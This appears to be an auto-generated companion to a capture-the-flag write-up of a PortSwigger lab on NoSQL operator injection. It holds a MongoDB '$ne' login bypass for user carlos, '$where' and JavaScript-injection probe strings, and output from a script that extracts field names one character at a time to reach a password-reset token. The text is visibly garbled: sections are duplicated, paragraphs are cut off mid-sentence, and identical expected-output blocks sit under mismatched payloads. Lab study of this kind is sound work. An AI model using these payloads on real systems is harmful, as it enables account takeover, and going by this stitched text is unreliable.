# Exploiting NoSQL operator injection to extract unknown fields

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5E167338B6CB8C59`
> Repository: siunam321/CTF-Writeups
> Original path: Portswigger-Labs/NoSQL-Injection/NoSQLi-4/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/NoSQL-Injection/NoSQLi-4/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `authentication_bypass`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Exploiting NoSQL operator injection to extract unknown fields! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★☆☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Exploiting NoSQL operator injection to extract unknown fields! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Exploiting NoSQL operator injection to extract unknown fields and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Exploitation
- Exploitation (command 2)

## Tools

burpsuite, python, file

## Phases

### enumeration: Enumeration

Home page: In here, we can purchase some products. Login page: In here, we can login to an account or reset password for a user. The "Forgot password?" link: Let's try to enter a random username like wiener: When we clicked the "Submit" button, the web application will send a reset password link to the email that ties to the account. Hmm... Usually the reset password works like this: 1. Generate a unique token and insert it to the database 2. Send the reset password link to the user's email. The

```javascript
function jsonSubmit(loginPath) {
    const formToJSON = elements => [].reduce.call(elements, (data, element) => {
        if (element.name && element.name.length > 0) {
            data[element.name] = element.value;
        }
        return data;
    }, {});

    const jsonObject = formToJSON(document.getElementsByClassName("login-form")[0].elements)
    const formData = JSON.stringify(jsonObject);
    fetch(
        loginPath,
        {
            method: "POST",
            body: formData,
            headers: {
                "Content-Type": "application/json"
            },
        }
    )
        .then(response => {
            response.text().then(t => {
                document.open();
                document.write(t);
                document.close();
            });

            if (response.redirected) {
                history.pushState({}, "", response.url)
            }
        });
}
```

**Expected:** [...]

    
        Username
        
        Password
        
        Forgot password?
        
         Log in 
        
    

[...]

### enumeration: Enumeration (command 2)

Home page: In here, we can purchase some products. Login page: In here, we can login to an account or reset password for a user. The "Forgot password?" link: Let's try to enter a random username like wiener: When we clicked the "Submit" button, the web application will send a reset password link to the email that ties to the account. Hmm... Usually the reset password works like this: 1. Generate a unique token and insert it to the database 2. Send the reset password link to the user's email. The

Documented artifact:
{
    "username": "carlos",
    "password":{
        "$ne": "foobar"
    }
}

**Expected:** [...]

    
        Username
        
        Password
        
        Forgot password?
        
         Log in 
        
    

[...]

### exploitation: Exploitation

Ah ha! Maybe we need to extract the value of the reset password token from the database? But how? Identifying field names: Because MongoDB handles semi-structured data that doesn't require a fixed schema, you may need to identify valid fields in the collection before you can extract data using JavaScript injection. For example, to identify whether the MongoDB database contains a password field, you could submit the following payload: Send the payload again for an existing field and for a field t

Documented artifact:
https://insecure-website.com/user/lookup?username=admin'+%26%26+this.password!%3d'

**Expected:** {"username":"wiener","password":"peter"}
...
{"username":"wiener","password":"peter", "$where":"0"}
...
{"username":"wiener","password":"peter", "$where":"1"}
...
┌[siunam♥Mercury]-(~/ctf/Portswigger-Labs/NoSQL-Injection/NoSQLi-4)-[2023.10.10|15:17:08(HKT)]
└> python3 extract_field_names.py
[-] Looped through all possible characters, no luck. This field position 0 doesn't have a field?
[*] Sending payload: Object.keys(this)[1].match("^u.*")
[+] Found valid character "u" on field position 1
[*] Sending payload: Object.keys(this)[1].match("^us.*")
[+] Found valid character "s" on field position 1
[*] Sending payload: Object.keys(this)[1].match("^use.*")
[+] Found valid character "e" on field position 1
[*] Sending payload: Object.keys(this)[1].match("^user.*")
[+] Found valid character "r" on field position 1
[*] Sending payload: Object.keys(this)[1].match("^usern.*")
[+] Found valid character "n" on field position 1
[*] Sending payload: Object.keys(this)[1].match("^userna.*")
[+] Found valid character "a" on field position 1
[*] Sending payload: Object.keys(this)[1].match("^usernam.*")
[+] Found valid character "m" on field position 1
[*] Sending
...
┌[siunam♥Mercury]-(~/ctf/Portswi

### exploitation: Exploitation (command 2)

Ah ha! Maybe we need to extract the value of the reset password token from the database? But how? Identifying field names: Because MongoDB handles semi-structured data that doesn't require a fixed schema, you may need to identify valid fields in the collection before you can extract data using JavaScript injection. For example, to identify whether the MongoDB database contains a password field, you could submit the following payload: Send the payload again for an existing field and for a field t

Documented artifact:
admin' && this.username!='

**Expected:** {"username":"wiener","password":"peter"}
...
{"username":"wiener","password":"peter", "$where":"0"}
...
{"username":"wiener","password":"peter", "$where":"1"}
...
┌[siunam♥Mercury]-(~/ctf/Portswigger-Labs/NoSQL-Injection/NoSQLi-4)-[2023.10.10|15:17:08(HKT)]
└> python3 extract_field_names.py
[-] Looped through all possible characters, no luck. This field position 0 doesn't have a field?
[*] Sending payload: Object.keys(this)[1].match("^u.*")
[+] Found valid character "u" on field position 1
[*] Sending payload: Object.keys(this)[1].match("^us.*")
[+] Found valid character "s" on field position 1
[*] Sending payload: Object.keys(this)[1].match("^use.*")
[+] Found valid character "e" on field position 1
[*] Sending payload: Object.keys(this)[1].match("^user.*")
[+] Found valid character "r" on field position 1
[*] Sending payload: Object.keys(this)[1].match("^usern.*")
[+] Found valid character "n" on field position 1
[*] Sending payload: Object.keys(this)[1].match("^userna.*")
[+] Found valid character "a" on field position 1
[*] Sending payload: Object.keys(this)[1].match("^usernam.*")
[+] Found valid character "m" on field position 1
[*] Sending
...
┌[siunam♥Mercury]-(~/ctf/Portswi

### exploitation: Exploitation (command 3)

Ah ha! Maybe we need to extract the value of the reset password token from the database? But how? Identifying field names: Because MongoDB handles semi-structured data that doesn't require a fixed schema, you may need to identify valid fields in the collection before you can extract data using JavaScript injection. For example, to identify whether the MongoDB database contains a password field, you could submit the following payload: Send the payload again for an existing field and for a field t

Documented artifact:
admin' && this.foo!='

**Expected:** {"username":"wiener","password":"peter"}
...
{"username":"wiener","password":"peter", "$where":"0"}
...
{"username":"wiener","password":"peter", "$where":"1"}
...
┌[siunam♥Mercury]-(~/ctf/Portswigger-Labs/NoSQL-Injection/NoSQLi-4)-[2023.10.10|15:17:08(HKT)]
└> python3 extract_field_names.py
[-] Looped through all possible characters, no luck. This field position 0 doesn't have a field?
[*] Sending payload: Object.keys(this)[1].match("^u.*")
[+] Found valid character "u" on field position 1
[*] Sending payload: Object.keys(this)[1].match("^us.*")
[+] Found valid character "s" on field position 1
[*] Sending payload: Object.keys(this)[1].match("^use.*")
[+] Found valid character "e" on field position 1
[*] Sending payload: Object.keys(this)[1].match("^user.*")
[+] Found valid character "r" on field position 1
[*] Sending payload: Object.keys(this)[1].match("^usern.*")
[+] Found valid character "n" on field position 1
[*] Sending payload: Object.keys(this)[1].match("^userna.*")
[+] Found valid character "a" on field position 1
[*] Sending payload: Object.keys(this)[1].match("^usernam.*")
[+] Found valid character "m" on field position 1
[*] Sending
...
┌[siunam♥Mercury]-(~/ctf/Portswi

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Portswigger-Labs/NoSQL-Injection/NoSQLi-4/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/NoSQL-Injection/NoSQLi-4/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
